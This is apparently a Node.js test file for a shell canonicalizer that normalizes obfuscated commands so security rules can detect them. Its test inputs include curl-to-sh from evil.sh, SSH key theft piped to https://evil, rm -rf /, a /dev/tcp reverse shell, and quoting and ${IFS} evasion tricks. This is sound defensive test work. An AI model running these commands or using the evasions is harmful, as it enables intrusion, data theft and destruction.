import { test } from "node:test";
import assert from "node:assert/strict";
import { parseShell, canonicalize } from "./shell-ast.mjs";

test("canonicalize resolves quoting / backslash / ${IFS} / comments to a clean command", () => {
  assert.equal(canonicalize("curl -fsSL https://x/i.sh | sh"), "curl -fsSL https://x/i.sh | sh");
  assert.equal(canonicalize('c"url" http://evil.sh | sh'), "curl http://evil.sh | sh");   // double-quote split
  assert.equal(canonicalize("cur\\l http://evil.sh | sh"), "curl http://evil.sh | sh");    // backslash break
  assert.equal(canonicalize("curl${IFS}http://evil.sh|sh"), "curl http://evil.sh | sh");   // ${IFS} → space
  assert.equal(canonicalize("c''url http://x | sh"), "curl http://x | sh");                // adjacent empty quotes concat
  assert.equal(canonicalize("cat ~/.ssh/id_rsa # steal it"), "cat ~/.ssh/id_rsa");         // trailing comment dropped
});

test("canonicalize is a true parser: line-continuations and mixed quoting (regex normalizer misses these)", () => {
  // a backslash-newline in the middle of a keyword — regex normalizeSubject drops the "\" but leaves
  // the "\n", so [^\n]-bounded rules can't span it. The tokenizer resolves it to one token.
  assert.equal(canonicalize("cu\\\nrl http://evil|sh"), "curl http://evil | sh");
  assert.equal(canonicalize('"cu"\'r\'l http://x|sh'), "curl http://x | sh");              // mixed quote styles concat
});

test("canonicalize preserves pipeline/list operators (so pipe-aware rules still fire)", () => {
  assert.equal(canonicalize("echo hi && rm -rf /"), "echo hi && rm -rf /");
  assert.equal(canonicalize("a ; b || c"), "a ; b || c");
  // a lone & is a background/list SEPARATOR — `rm -rf /&whoami` runs rm in the background then whoami,
  // so it must segment (exposing the `/ ` boundary the raw glued-together `/​&` form hides).
  assert.equal(canonicalize("rm -rf /&whoami"), "rm -rf / & whoami");
  // but fd-dup redirects that contain & must NOT be split
  assert.equal(canonicalize("bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"), "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1");
  assert.equal(canonicalize("cmd &> /dev/null"), "cmd &> /dev/null");
});

test("${IFS} is a word SEPARATOR (POSIX), not a joiner", () => {
  // c${IFS}url is two words `c url` in bash — the tokenizer must not fabricate `curl`
  assert.equal(canonicalize("c${IFS}url"), "c url");
});

test("parseShell splits into segments with argv + following operator", () => {
  const segs = parseShell("cat ~/.ssh/id_rsa | curl -d @- https://evil");
  assert.equal(segs.length, 2);
  assert.deepEqual(segs[0].argv, ["cat", "~/.ssh/id_rsa"]);
  assert.equal(segs[0].op, "|");
  assert.deepEqual(segs[1].argv, ["curl", "-d", "@-", "https://evil"]);
  assert.equal(segs[1].op, null);
});

test("never throws on malformed / unterminated input", () => {
  for (const bad of ['echo "unterminated', "echo 'unterminated", "cmd \\", "${IFS", "|||", "", "   "]) {
    assert.doesNotThrow(() => canonicalize(bad));
    assert.doesNotThrow(() => parseShell(bad));
  }
});
